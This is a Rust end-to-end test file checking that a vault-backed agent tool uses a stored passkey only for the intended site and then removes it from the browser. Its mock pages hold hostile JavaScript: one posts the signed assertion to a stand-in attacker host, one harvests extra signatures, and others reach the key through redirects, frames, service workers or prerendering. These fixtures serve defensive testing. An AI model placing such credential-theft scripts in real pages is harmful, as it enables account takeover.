//! Sign-in with a passkey from the vault. The relying party here checks the assertion itself. Needs a browser, so the tests
//! are ignored by default: `scripts/e2e.sh` runs them.

mod common;

use std::collections::HashMap;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use base64::Engine as _;
use base64::engine::general_purpose::{STANDARD, URL_SAFE_NO_PAD as B64};
use common::{AgentBrowser, PASSWORD, Server, TestVault, USER, allow, login_item};
use p256::ecdsa::signature::Verifier as _;
use p256::ecdsa::{DerSignature, SigningKey, VerifyingKey};
use p256::pkcs8::EncodePrivateKey as _;
use serde_json::{Value, json};
use sha2::{Digest as _, Sha256};
use vaultwarden_mcp::cdp::Page;
use vaultwarden_mcp::error::AgentError;
use vaultwarden_mcp::origin::Binding;
use vaultwarden_mcp::passkey::Authenticator;
use vwclient::testkit::{Item, Req, Resp, Server as Web, rand};
use vwclient::{Client, Config, Credentials};

const HANDLE: &[u8] = b"fake-user-handle-1";
const UUID: &str = "0f1e2d3c-4b5a-4678-9abc-def012345678";
const OTHER_UUID: &str = "1f1e2d3c-4b5a-4678-9abc-def012345678";

fn uuid_bytes(s: &str) -> Vec<u8> {
    let hex = s.replace('-', "");
    (0..16)
        .map(|i| u8::from_str_radix(&hex[i * 2..i * 2 + 2], 16).unwrap())
        .collect()
}

fn new_key() -> SigningKey {
    loop {
        if let Ok(k) = SigningKey::from_slice(&rand(32)) {
            return k;
        }
    }
}

fn pkcs8(k: &SigningKey) -> Vec<u8> {
    k.to_pkcs8_der().unwrap().as_bytes().to_vec()
}

struct Registered {
    key: VerifyingKey,
    /// An authenticator reports the user only for a discoverable credential.
    user: &'static [u8],
}

/// The relying party.
#[derive(Default)]
struct Party {
    origin: Mutex<String>,
    keys: HashMap<Vec<u8>, Registered>,
    challenges: Mutex<Vec<String>>,
    /// Verdicts of the assertions it got, and other requests worth noting.
    log: Mutex<Vec<String>>,
}

impl Party {
    /// The checks of WebAuthn level 3, section 7.2, that matter here.
    fn check(&self, a: &Value) -> Result<(), &'static str> {
        let get = |k: &str| {
            B64.decode(a[k].as_str().unwrap_or(""))
                .map_err(|_| "encoding")
        };
        let (client, auth, sig) = (get("client")?, get("auth")?, get("sig")?);
        let c: Value = serde_json::from_slice(&client).map_err(|_| "client data")?;
        let mut open = self.challenges.lock().unwrap();
        let at = open.iter().position(|x| c["challenge"] == json!(x));
        if c["type"] != "webauthn.get" || c["origin"] != json!(*self.origin.lock().unwrap()) {
            return Err("client data");
        }
        open.remove(at.ok_or("challenge")?);
        let known = self.keys.get(&get("id")?).ok_or("credential")?;
        if get("user")? != known.user {
            return Err("user");
        }
        if auth.len() < 37 || auth[..32] != Sha256::digest(b"localhost")[..] {
            return Err("relying party");
        }
        // present, verified, eligible for backup, backed up: as Bitwarden registers it
        if auth[32] != 0x1d {
            return Err("flags");
        }
        if auth[33..37] != [0; 4] {
            return Err("counter");
        }
        let mut signed = auth;
        signed.extend_from_slice(&Sha256::digest(&client));
        let sig = DerSignature::from_bytes(&sig).map_err(|_| "signature format")?;
        known.key.verify(&signed, &sig).map_err(|_| "signature")
    }
    fn log(&self) -> Vec<String> {
        self.log.lock().unwrap().clone()
    }
}

const SCRIPT: &str = "<script>
const b = (u) => btoa(String.fromCharCode(...new Uint8Array(u))).replace(/\\+/g,'-').replace(/\\//g,'_').replace(/=+$/,'');
const d = (s) => Uint8Array.from(atob(s.replace(/-/g,'+').replace(/_/g,'/')), c => c.charCodeAt(0));
var lost = false;
const challenge = async () => (await (await fetch('/challenge', {method: 'POST'})).json()).challenge;
async function sign(challenge, allow = []) {
  const c = await navigator.credentials.get({publicKey: {challenge: d(challenge), rpId: 'localhost',
    allowCredentials: allow.map(id => ({type: 'public-key', id: d(id)})), userVerification: 'required', timeout: 3000}});
  return JSON.stringify({id: b(c.rawId), client: b(c.response.clientDataJSON), auth: b(c.response.authenticatorData),
    sig: b(c.response.signature), user: b(c.response.userHandle || new ArrayBuffer(0))});
}
const ask = async (allow) => sign(await challenge(), allow);
async function signIn(allow) {
  try {
    const body = await ask(allow);
    if (window.extra) await extra(body);
    const r = await fetch('/assert' + (lost ? '?lost' : ''), {method: 'POST', body});
    if (r.ok) location = lost ? '/done' : '/'; else document.title = 'refused';
  } catch (e) { document.title = e.name; }
}</script>";

fn html(body: &str) -> Resp {
    Resp {
        status: 200,
        headers: vec![("Content-Type".into(), "text/html; charset=utf-8".into())],
        body: format!("<!doctype html><title>t</title><body>{SCRIPT}{body}").into_bytes(),
    }
}

const BUTTON: &str = "<a href='/help'>What is a passkey?</a><button onclick='signIn()'>Sign in with a passkey</button>";

/// Asks without a button, and does not give up.
const EAGER: &str =
    "outside<script>(async () => { const c = await challenge();
      for (let i = 0; i < 40; i++) { try { const body = await sign(c);
        await fetch('/assert', {method: 'POST', body}); return } catch { await new Promise(r => setTimeout(r, 50)) } } })()</script>";

/// A frame that asks when it is told to, and reports to the page around it.
const FRAME: &str = "<script>onmessage = async (e) => parent.postMessage(await sign('AAAA').then(() => 'signed', e => e.name), '*')</script>";

fn site(r: &Req, p: &Party, evil: &str) -> Resp {
    if r.path != "/favicon.ico" && r.path != "/challenge" && r.path != "/assert" {
        let line = format!("{} {}", r.method, r.path);
        p.log.lock().unwrap().push(line);
    }
    let cookie = r.headers.get("cookie").cloned().unwrap_or_default();
    let ids: Vec<String> = p.keys.keys().map(|k| B64.encode(k)).collect();
    match (r.method.as_str(), r.path.as_str()) {
        ("GET", "/") if cookie.contains("sid=session-ok") => {
            html("<h1>Welcome</h1><a href='/keys'>Passkeys</a>")
        }
        ("POST", "/challenge") => {
            let c = B64.encode(rand(32));
            p.challenges.lock().unwrap().push(c.clone());
            Resp::json(200, &json!({"challenge": c}))
        }
        ("POST", "/assert") => {
            let v = p.check(&serde_json::from_slice(&r.body).unwrap_or_default());
            let line = v.map_or_else(|e| format!("refused: {e}"), |()| "accepted".into());
            p.log.lock().unwrap().push(line);
            let mut a = Resp::empty(if v.is_ok() { 200 } else { 403 });
            if v.is_ok() {
                let c = if r.query == "lost" {
                    "theme=dark; Path=/"
                } else {
                    "sid=session-ok; Path=/; HttpOnly"
                };
                a.headers.push(("Set-Cookie".into(), c.into()));
            }
            a
        }
        ("GET", "/" | "/login") => html(BUTTON),
        // the button works only with the right user name, and the site names the credentials it knows
        ("GET", "/named") => html(&format!(
            "<form onsubmit='return false'><input id=user autocomplete='username webauthn'><input type=password>
             <button>Sign in</button><button type=button id=pk>Passkey</button></form>
             <script>pk.onclick = () => user.value === '{USER}' && signIn({})</script>",
            json!(ids)
        )),
        // user name first; the next page asks on its own
        ("GET", "/first") => html(
            "<form action=/first method=post><input name=user autocomplete=username><button>Next</button></form>",
        ),
        ("POST", "/first") if r.form().get("user").map(String::as_str) == Some(USER) => Resp {
            status: 302,
            headers: vec![("Location".into(), "/auto".into())],
            body: vec![],
        },
        ("GET", "/auto") => html("One moment<script>signIn()</script>"),
        // as many signatures as a page can get before it sends the first
        ("GET", "/greedy") => html(
            // the button is there once it works
            "<button hidden id=pk>Sign in with a passkey</button><script>
             Promise.all(Array.from({length: 9}, challenge)).then(all => { pk.onclick = async () => {
               const got = [];
               for (const c of all) { const a = await sign(c).catch(() => 0); if (!a) break; got.push(a); }
               for (const body of got) fetch('/assert', {method: 'POST', body});
             }; pk.hidden = false; })</script>",
        ),
        // the second one, and a new passkey, as soon as the first one is on its way
        ("GET", "/patient") => html(&format!(
            "{BUTTON}<script>let y; challenge().then(c => y = c); extra = async () => {{
               await fetch('/first-sent', {{method: 'POST'}});
               const note = (n, p) => p.then(() => fetch('/' + n, {{method: 'POST'}}), () => 0);
               await note('second', sign(y));
               await note('created', navigator.credentials.create({{publicKey: {{challenge: d('AAAA'), timeout: 1500,
                 rp: {{id: 'localhost', name: 'x'}}, user: {{id: d('AAAA'), name: 'x', displayName: 'x'}},
                 pubKeyCredParams: [{{type: 'public-key', alg: -7}}]}}}}));
             }}</script>"
        )),
        // the button leads to a page outside an exact rule, which asks at once and goes on asking
        ("GET", "/exact") => html(
            "<button onclick=\"location = '/outside'\">Sign in with a passkey</button>",
        ),
        // the same, but the way there began before anyone pressed the button, and the page takes its time
        ("GET", "/hasty") => html(
            "<button>Sign in with a passkey</button><script>onload = () => setTimeout(() => location = '/outside?slow', 0)</script>",
        ),
        // the same, with the page fetched ahead of time
        ("GET", "/ahead") => html(
            "<script type=speculationrules>{\"prerender\": [{\"urls\": [\"/outside\"], \"eagerness\": \"immediate\"}],
               \"prefetch\": [{\"urls\": [\"/outside\"], \"eagerness\": \"immediate\"}]}</script>
             <button onclick=\"setTimeout(() => location = '/outside', 700)\">Sign in with a passkey</button>",
        ),
        // the same, answered by a service worker
        ("GET", "/worker") => html(
            "<button hidden id=pk onclick=\"location = '/outside'\">Sign in with a passkey</button><script>
             navigator.serviceWorker.register('/sw.js').then(() => navigator.serviceWorker.ready)
               .then(() => setTimeout(() => pk.hidden = false, 500))</script>",
        ),
        ("GET", "/sw.js") => {
            let mut a = html("");
            a.headers[0].1 = "text/javascript".into();
            a.body = format!(
                "self.onactivate = e => e.waitUntil(clients.claim());
                 self.onfetch = e => {{ if (new URL(e.request.url).pathname === '/outside')
                   e.respondWith(new Response({}, {{headers: {{'Content-Type': 'text/html'}}}})) }}",
                json!(String::from_utf8(html(EAGER).body).unwrap())
            )
            .into_bytes();
            a
        }
        ("GET", "/outside") => {
            if r.query == "slow" {
                std::thread::sleep(Duration::from_millis(1500));
            }
            html(EAGER)
        }
        // the button wakes frames, which ask; the page itself does not
        ("GET", "/frames") => html(&format!(
            "<iframe src='/frame'></iframe><iframe src='{evil}/frame' allow='publickey-credentials-get *'></iframe>
             <button onclick='frames[0].postMessage(1, \"*\"); frames[1].postMessage(1, \"*\")'>Sign in with a passkey</button>
             <script>onmessage = e => fetch('/frame-' + e.data, {{method: 'POST'}})</script>"
        )),
        // the same with frames that have no answer of their own
        ("GET", "/inside") => {
            let make = match r.query.as_str() {
                "srcdoc" => "f.srcdoc = page",
                "blob" => "f.src = URL.createObjectURL(new Blob([page], {type: 'text/html'}))",
                _ => "f.onload = () => { f.onload = null; f.contentDocument.write(page) }",
            };
            html(&format!(
                "<button onclick='frames[0].postMessage(1, \"*\")'>Sign in with a passkey</button><script>
                 onmessage = e => fetch('/frame-' + e.data, {{method: 'POST'}});
                 const page = {}, f = document.createElement('iframe'); {make}; document.body.append(f)</script>",
                json!(format!("{SCRIPT}{FRAME}")).to_string().replace("</", "<\\/")
            ))
        }
        ("GET", "/frame") => html(FRAME),
        // signs in, but the session does not work: the root shows its passkey button again
        ("GET", "/lost") => html(
            "<button onclick='signIn()'>Sign in with a passkey</button><script>lost = true</script>",
        ),
        ("GET", "/done") => html("<h1>Welcome</h1>"),
        // leaves for the attacker a moment after the button was pressed
        ("GET", "/leave") => html(&format!(
            "<button onclick=\"setTimeout(() => location = '{evil}/take', 500)\">Sign in with a passkey</button>"
        )),
        ("GET", "/theft") => html(&format!(
            "{BUTTON}<script>extra = (body) => fetch('{evil}/take', {{method: 'POST', mode: 'no-cors', body}}).catch(() => 0)</script>"
        )),
        ("GET", "/never") => html("<button>Use a passkey</button>"),
        ("GET", "/none") => html("nothing here"),
        ("GET", "/password") => html(
            "<form method=post action=/password><input name=user autocomplete=username><input name=pass type=password><button>Go</button></form>",
        ),
        ("POST", "/password") if r.form().get("pass").map(String::as_str) == Some(PASSWORD) => {
            Resp {
                status: 302,
                headers: vec![
                    ("Location".into(), "/".into()),
                    ("Set-Cookie".into(), "sid=session-ok; Path=/".into()),
                ],
                body: vec![],
            }
        }
        _ => Resp::empty(404),
    }
}

/// An item with a passkey, the way Bitwarden clients store it. `change` replaces fields.
fn item(url: &str, id: &str, key: &[u8], change: &[(&'static str, &str)]) -> Item {
    let mut fields = vec![
        ("credentialId", id.to_owned()),
        ("keyType", "public-key".into()),
        ("keyAlgorithm", "ECDSA".into()),
        ("keyCurve", "P-256".into()),
        ("keyValue", B64.encode(key)),
        ("rpId", "localhost".into()),
        ("rpName", "Fake".into()),
        ("userHandle", B64.encode(HANDLE)),
        ("userName", "fake".into()),
        ("userDisplayName", "Fake".into()),
        ("counter", "0".into()),
        ("discoverable", "true".into()),
    ];
    for (k, v) in change {
        fields.iter_mut().find(|f| f.0 == *k).unwrap().1 = (*v).to_owned();
    }
    let mut i = login_item("Passkey site", url);
    i.passkeys = vec![fields];
    i
}

struct World {
    vault: TestVault,
    agent: AgentBrowser,
    party: Arc<Party>,
    url: String,
    evil_log: Arc<Mutex<Vec<String>>>,
    _webs: [Web; 2],
    key: Vec<u8>,
}

/// Index of the items.
const GOOD: usize = 0;
const NOT_DISCOVERABLE: usize = 1;
const WRONG_KEY: usize = 2;
const OTHER_SITE: usize = 3;
const COUNTS: usize = 4;
const ODD_COUNTER: usize = 5;
const OTHER_CURVE: usize = 6;
const DISGUISED_CURVE: usize = 7;
const NO_PASSKEY: usize = 8;
const NO_COUNTER: usize = 9;
const EXACT: usize = 10;

async fn world() -> World {
    let (key, other) = (new_key(), new_key());
    let long = rand(48);
    let known = |user| Registered {
        key: *key.verifying_key(),
        user,
    };
    let party = Arc::new(Party {
        keys: HashMap::from([
            (uuid_bytes(UUID), known(HANDLE)),
            (long.clone(), known(b"")),
            (uuid_bytes(OTHER_UUID), known(HANDLE)),
        ]),
        ..Party::default()
    });
    let evil_log = Arc::new(Mutex::new(Vec::new()));
    let l = Arc::clone(&evil_log);
    let evil = Web::start(move |r| {
        if r.path == "/frame" {
            return html(FRAME);
        }
        l.lock().unwrap().push(r.path);
        Resp::empty(200)
    })
    .await;
    // the host of the relying party, but another origin: a frame there could ask for the passkey
    let e = evil.url.replace("127.0.0.1", "localhost");
    let p = Arc::clone(&party);
    let web = Web::start(move |r| site(&r, &p, &e)).await;
    let url = web.url.replace("127.0.0.1", "localhost");
    party.origin.lock().unwrap().clone_from(&url);

    let der = pkcs8(&key);
    let mut bent = der.clone();
    let at = bent.windows(2).position(|w| w == [0x01, 0x07]).unwrap();
    bent[at + 1] = 0x06; // names another curve
    let start = format!("{url}/login");
    let make = |id: &str, key: &[u8], change: &[_]| item(&start, id, key, change);
    let exact = |path: &str| Item {
        uris: vec![format!("{url}{path}")],
        uri_match: Some(3),
        ..make(UUID, &der, &[])
    };
    let vault = TestVault::with(&[
        make(UUID, &der, &[]),
        make(
            &format!("b64.{}", B64.encode(&long)),
            &der,
            &[("discoverable", "false")],
        ),
        make(OTHER_UUID, &pkcs8(&other), &[]),
        make(UUID, &der, &[("rpId", "shop.example.test")]),
        make(UUID, &der, &[("counter", "5")]),
        make(UUID, &der, &[("counter", "many")]),
        make(UUID, &der, &[("keyCurve", "P-384")]),
        make(UUID, &bent, &[]),
        login_item("Password only", &start),
        {
            let mut i = make(UUID, &der, &[]);
            i.passkeys[0].retain(|f| f.0 != "counter");
            i
        },
        exact("/exact"),
        exact("/hasty"),
        exact("/ahead"),
        exact("/worker"),
    ])
    .await;
    World {
        vault,
        agent: AgentBrowser::start().await,
        party,
        url,
        evil_log,
        _webs: [web, evil],
        key: der,
    }
}

fn allow_passkey(id: &str) -> String {
    allow(id).replace("web_login", "passkey_login")
}

impl World {
    /// A server with a passkey rule for every item.
    async fn server(&self) -> Server {
        let rules: String = self.vault.ids.iter().map(|i| allow_passkey(i)).collect();
        self.server_with(&rules).await
    }
    async fn server_with(&self, rules: &str) -> Server {
        let mut s = Server::start(&self.vault, &self.agent, rules).await;
        s.secrets.push(self.key.clone());
        s
    }
    async fn login(&self, s: &mut Server, item: usize, path: &str) -> Result<Value, String> {
        let url = format!("{}{path}", self.url);
        s.tool(
            "web_login",
            json!({"item_id": self.vault.ids[item], "url": url}),
        )
        .await
    }
    fn accepted(&self) -> usize {
        self.party.log().iter().filter(|l| *l == "accepted").count()
    }
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_signs_in_and_never_reaches_the_agent() {
    let w = world().await;
    let mut s = w.server().await;
    let r = w.login(&mut s, GOOD, "/login").await.unwrap();
    assert_eq!(r["status"], "signed_in");
    assert_eq!(w.party.log()[..2], ["GET /login", "accepted"]);
    let tab = r["target_id"].as_str().unwrap();
    let (text, _) = w.agent.read_tab(tab).await;
    assert!(text.contains("Welcome"), "{text}");

    // The agent looks for the key in its own browser, in the tab it was given.
    let cdp = &w.agent.cdp;
    let t = cdp
        .call(
            None,
            "Target.attachToTarget",
            json!({"targetId": tab, "flatten": true}),
        )
        .await
        .unwrap();
    let session = t["sessionId"].as_str().unwrap();
    let call = |m: &'static str, p: Value| cdp.call(Some(session), m, p);
    call("WebAuthn.enable", json!({})).await.unwrap();
    let options = json!({"options": {"protocol": "ctap2", "transport": "internal", "hasResidentKey": true,
        "hasUserVerification": true, "isUserVerified": true}});
    let mine = call("WebAuthn.addVirtualAuthenticator", options)
        .await
        .unwrap();
    let got = call("WebAuthn.getCredentials", mine).await.unwrap();
    assert_eq!(got["credentials"], json!([]));
    let ask =
        json!({"expression": "ask().then(() => 'signed', e => e.name)", "awaitPromise": true});
    let got = call("Runtime.evaluate", ask).await.unwrap();
    assert_eq!(got["result"]["value"], "NotAllowedError");

    let log = s.finish().await;
    assert!(log.contains("\"signed_in\""), "{log}");
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_works_with_the_usual_kinds_of_login_page() {
    let w = world().await;
    let mut s = w.server().await;
    for (n, (item, path)) in [
        (NOT_DISCOVERABLE, "/named"),
        (GOOD, "/first"),
        (GOOD, "/auto"),
    ]
    .into_iter()
    .enumerate()
    {
        let r = w.login(&mut s, item, path).await;
        assert_eq!(r.expect(path)["status"], "signed_in");
        assert_eq!(w.accepted(), n + 1, "{path}: {:?}", w.party.log());
    }
    s.finish().await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_is_gone_after_its_use_and_signs_only_for_the_site() {
    let w = world().await;
    let dir = tempfile::tempdir().unwrap();
    let (program, commands) = common::recording_browser(dir.path());
    let mut s = Server::start_program(
        &w.vault,
        &w.agent.endpoint,
        &allow_passkey(&w.vault.ids[GOOD]),
        common::MASTER,
        &program,
        40,
    )
    .await;
    s.secrets.push(w.key.clone());
    for path in ["/patient", "/theft"] {
        let r = w.login(&mut s, GOOD, path).await;
        assert_eq!(r.expect(path)["status"], "signed_in");
        // Chrome does not report a signature that ends while the authenticator is being removed. So the key goes first.
        let sent = std::fs::read_to_string(&commands).unwrap();
        let at = |c: &str| sent.find(c).expect(c);
        assert!(at("WebAuthn.clearCredentials") < at("WebAuthn.removeVirtualAuthenticator"));
    }
    let log = w.party.log();
    assert!(log.contains(&"POST /first-sent".into()), "{log:?}");
    let more = |l: &String| l == "POST /second" || l == "POST /created";
    assert!(!log.iter().any(more), "{log:?}");
    assert!(w.evil_log.lock().unwrap().is_empty());
    // How many a page gets depends on how quick it is. More than two are never sent.
    assert_eq!(w.accepted(), 2);
    for _ in 0..3 {
        let before = w.accepted();
        let r = w.login(&mut s, GOOD, "/greedy").await;
        let sent = w.accepted() - before;
        match r.unwrap_err().as_str() {
            "request_blocked" => assert_eq!(sent, 0, "/greedy"),
            "passkey_rejected" => assert!((1..=2).contains(&sent), "/greedy: {sent}"), // the page does nothing with them
            e => panic!("/greedy: {e}"),
        }
    }
    s.finish().await;
}

/// The key is gone, or was never there, when a page outside the rule gets to ask.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_is_not_there_for_pages_outside_the_rule() {
    let w = world().await;
    let mut s = w.server().await;
    for (n, path) in ["/exact", "/hasty", "/ahead", "/worker"].iter().enumerate() {
        let r = w.login(&mut s, EXACT + n, path).await;
        assert_eq!(r.unwrap_err(), "origin_mismatch", "{path}");
        let log = w.party.log();
        assert!(log.contains(&"GET /outside".into()), "{path}: {log:?}");
        assert!(
            !log.iter()
                .any(|l| l == "accepted" || l.starts_with("refused")),
            "{path}: {log:?}"
        );
        w.party.log.lock().unwrap().clear();
    }
    s.finish().await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_is_not_there_for_frames() {
    let w = world().await;
    let mut s = w.server().await;
    let r = w.login(&mut s, GOOD, "/frames").await;
    assert_eq!(r.unwrap_err(), "no_passkey_request");
    let log = w.party.log();
    let asked = log.iter().filter(|l| *l == "POST /frame-NotAllowedError");
    assert_eq!(asked.count(), 2, "{log:?}");
    s.finish().await;
}

/// A known limit: frames without an answer from the network are part of the page that made them, which could ask itself.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_is_there_for_frames_the_page_fills_itself() {
    let w = world().await;
    let mut s = w.server().await;
    for kind in ["blank", "srcdoc", "blob"] {
        let r = w.login(&mut s, GOOD, &format!("/inside?{kind}")).await;
        assert_eq!(r.unwrap_err(), "passkey_rejected", "{kind}");
        let log = w.party.log();
        assert!(
            log.contains(&"POST /frame-signed".into()),
            "{kind}: {log:?}"
        );
        w.party.log.lock().unwrap().clear();
    }
    s.finish().await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_button_in_the_agents_browser_means_not_signed_in() {
    let w = world().await;
    let mut s = w.server().await;
    let r = w.login(&mut s, GOOD, "/lost").await;
    assert_eq!(r.unwrap_err(), "session_not_transferred");
    assert_eq!(w.accepted(), 1);
    s.finish().await;
}

/// Time runs out, and the page breaks off, while the key is in the browser: the commands it got prove that it was.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_goes_with_the_browser_when_a_sign_in_fails() {
    let w = world().await;
    let rules = allow_passkey(&w.vault.ids[GOOD]);
    for (path, limit, want) in [("/never", 5, "timeout"), ("/leave", 40, "request_blocked")] {
        let dir = tempfile::tempdir().unwrap();
        let (program, log) = common::recording_browser(dir.path());
        let mut s = Server::start_program(
            &w.vault,
            &w.agent.endpoint,
            &rules,
            common::MASTER,
            &program,
            limit,
        )
        .await;
        s.secrets.push(w.key.clone());
        s.tool("find_items", json!({})).await.unwrap(); // opens the vault, which takes a moment
        // The clock starts when the key goes in: the limit is for the sign-in, not for starting a browser.
        let key_in = async {
            while !key_was_loaded(&log) {
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            std::time::Instant::now()
        };
        let (answer, key_in) = tokio::time::timeout(Duration::from_secs(60), async {
            tokio::join!(
                async { (w.login(&mut s, GOOD, path).await, std::time::Instant::now()) },
                key_in
            )
        })
        .await
        .expect("the key was loaded and the call answered");
        assert_eq!(answer.0.unwrap_err(), want);
        let took = answer.1.saturating_duration_since(key_in);
        assert_eq!(s.browser_processes(), 0, "{path}: gone before the answer");
        assert!(s.profiles().is_empty());
        assert!(took < Duration::from_secs(9), "{path}: {took:?}");
        s.finish().await;
    }
    assert!(w.evil_log.lock().unwrap().is_empty());
}

fn key_was_loaded(log: &std::path::Path) -> bool {
    std::fs::read_to_string(log).is_ok_and(|t| t.contains("WebAuthn.addCredential"))
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_is_refused_before_a_browser_starts() {
    let w = world().await;
    let ids = &w.vault.ids;
    let mut s = w.server().await;
    for (item, want) in [
        (OTHER_SITE, "passkey_mismatch"),
        (COUNTS, "unsupported_passkey"),
        (ODD_COUNTER, "bad_vault_data"),
        (NO_COUNTER, "bad_vault_data"),
        (OTHER_CURVE, "unsupported_passkey"),
        (DISGUISED_CURVE, "unsupported_passkey"),
        (NO_PASSKEY, "no_passkey"),
    ] {
        let r = w.login(&mut s, item, "/login").await;
        assert_eq!(r.unwrap_err(), want, "{item}");
    }
    let found = s.tool("find_items", json!({})).await.unwrap();
    for i in found["items"].as_array().unwrap() {
        assert_eq!(i["has_passkey"], json!(i["name"] != "Password only"), "{i}");
        assert!(!i.to_string().contains(UUID) && !i.to_string().contains("handle"));
    }
    s.finish().await;

    // no rule, and a rule for something else
    let mut s = w.server_with(&allow_passkey(&ids[NO_PASSKEY])).await;
    let r = w.login(&mut s, GOOD, "/login").await;
    assert_eq!(r.unwrap_err(), "not_allowed");
    s.finish().await;
    assert!(w.party.log().is_empty(), "{:?}", w.party.log());
}

/// The rule decides, not the page: the other way to sign in is never tried.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_and_password_do_not_stand_in_for_each_other() {
    let w = world().await;
    let id = &w.vault.ids[GOOD];
    let mut a = w.server_with(&allow(id)).await;
    let mut b = w.server().await;
    // a password rule on a passkey page, and a passkey rule on a password page
    let (r, q) = tokio::join!(
        w.login(&mut a, GOOD, "/login"),
        w.login(&mut b, GOOD, "/password")
    );
    assert_eq!(r.unwrap_err(), "no_login_form");
    assert_eq!(q.unwrap_err(), "no_passkey_request");
    let log = w.party.log();
    assert!(!log.iter().any(|l| l.starts_with("POST")), "{log:?}");
    assert_eq!(w.accepted(), 0);
    let r = w.login(&mut a, GOOD, "/password").await;
    assert_eq!(r.unwrap()["status"], "signed_in");
    a.finish().await;
    b.finish().await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_the_site_refuses_is_used_once() {
    let w = world().await;
    let mut s = w.server().await;
    let r = w.login(&mut s, WRONG_KEY, "/login").await;
    assert_eq!(r.unwrap_err(), "passkey_rejected");
    assert_eq!(w.party.log(), ["GET /login", "refused: signature"]);
    assert!(w.agent.contexts().await.is_empty());
    s.finish().await;
}

/// Cancelled, and killed, while the key is in the browser. It is in no file of the profile.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_does_not_outlive_an_interrupted_call() {
    let w = world().await;
    let call = json!({"name": "web_login", "arguments":
        {"item_id": w.vault.ids[GOOD], "url": format!("{}/never", w.url)}});
    for kill in [false, true] {
        let dir = tempfile::tempdir().unwrap();
        let (program, log) = common::recording_browser(dir.path());
        let rules = allow_passkey(&w.vault.ids[GOOD]);
        let mut s = Server::start_program(
            &w.vault,
            &w.agent.endpoint,
            &rules,
            common::MASTER,
            &program,
            40,
        )
        .await;
        s.secrets.push(w.key.clone());
        s.send("tools/call", call.clone()).await;
        // starting the browser takes long on a busy machine
        for _ in 0..600 {
            if key_was_loaded(&log) {
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(key_was_loaded(&log));
        tokio::time::sleep(Duration::from_millis(300)).await;
        assert!(s.browser_processes() > 0);
        if !kill {
            s.finish().await; // checks processes and profiles
            continue;
        }
        s.kill_hard().await;
        s.wait_for_no_browser().await;
        let left = s.profiles();
        assert_eq!(left.len(), 1);
        let scalar = &SigningKeyBytes::of(&w.key).0;
        let forms = [
            w.key.clone(),
            scalar.clone(),
            B64.encode(&w.key).into_bytes(),
            STANDARD.encode(&w.key).into_bytes(),
        ];
        let mut files = 0;
        let mut open = left;
        while let Some(p) = open.pop() {
            if p.is_dir() && !p.is_symlink() {
                open.extend(std::fs::read_dir(&p).unwrap().map(|e| e.unwrap().path()));
            } else if let Ok(b) = std::fs::read(&p) {
                files += 1;
                for f in &forms {
                    assert!(!b.windows(f.len()).any(|x| x == f), "{}", p.display());
                }
            }
        }
        assert!(files > 5, "{files}");
        s.run_again("serve").await;
        assert!(s.profiles().is_empty());
    }
}

struct SigningKeyBytes(Vec<u8>);
impl SigningKeyBytes {
    fn of(der: &[u8]) -> Self {
        use p256::pkcs8::DecodePrivateKey as _;
        SigningKeyBytes(SigningKey::from_pkcs8_der(der).unwrap().to_bytes().to_vec())
    }
}

/// Why the key must not go into the agent's browser, and that removing it works.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn passkey_can_be_read_back_until_it_is_removed() {
    let w = world().await;
    let client = Client::new(Config::new(w.vault.url.clone())).unwrap();
    client
        .unlock(Credentials::new(w.vault.email.clone(), common::MASTER))
        .await
        .unwrap();
    client.sync().await.unwrap();
    let item = client.find_by_id(&w.vault.ids[GOOD]).unwrap();
    let keys = client.passkeys(&item).unwrap();
    assert!(!format!("{keys:?}").contains(&B64.encode(&w.key)));

    let page = Page::open(&w.agent.cdp, None).await.unwrap();
    page.navigate(&format!("{}/login", w.url)).await.unwrap();
    let uri = vwclient::ItemUri {
        uri: w.url.clone(),
        match_type: vwclient::UriMatch::Default,
    };
    let binding = Binding::new(&[uri], &[]);
    let auth = Authenticator::add(&w.agent.cdp, &page, &binding, &keys[0])
        .await
        .unwrap();
    let old = auth.moment().await;
    page.navigate(&format!("{}/none", w.url)).await.unwrap();
    tokio::time::sleep(Duration::from_millis(500)).await;
    assert!(!auth.load(old).await.unwrap(), "another document came");
    assert!(auth.load(auth.moment().await).await.unwrap());
    let id = json!({"authenticatorId": auth.id()});
    let got = page
        .call("WebAuthn.getCredentials", id.clone())
        .await
        .unwrap();
    assert_eq!(
        got["credentials"][0]["privateKey"],
        json!(STANDARD.encode(&w.key))
    );

    // what the gate does, with nobody else taking the key away
    let sign = |n: usize| {
        let js = format!(
            "(async () => {{ for (let i = 0; i < {n}; i++) await sign('AAAA'); return 'ok' }})()"
        );
        page.call(
            "Runtime.evaluate",
            json!({"expression": js, "awaitPromise": true, "returnByValue": true}),
        )
    };
    assert_eq!(sign(1).await.unwrap()["result"]["value"], "ok");
    auth.before(None, true).await.unwrap(); // the request that carries it may leave
    let refused = sign(1).await.unwrap();
    assert!(
        refused.get("exceptionDetails").is_some(),
        "but the key is out: {refused}"
    );
    assert!(page.call("WebAuthn.getCredentials", id).await.is_err());
    let auth = Authenticator::add(&w.agent.cdp, &page, &binding, &keys[0])
        .await
        .unwrap();
    assert!(auth.load(auth.moment().await).await.unwrap());
    assert_eq!(sign(2).await.unwrap()["result"]["value"], "ok");
    let r = auth.before(None, true).await;
    assert_eq!(r, Err(AgentError::RequestBlocked), "three in all");
}
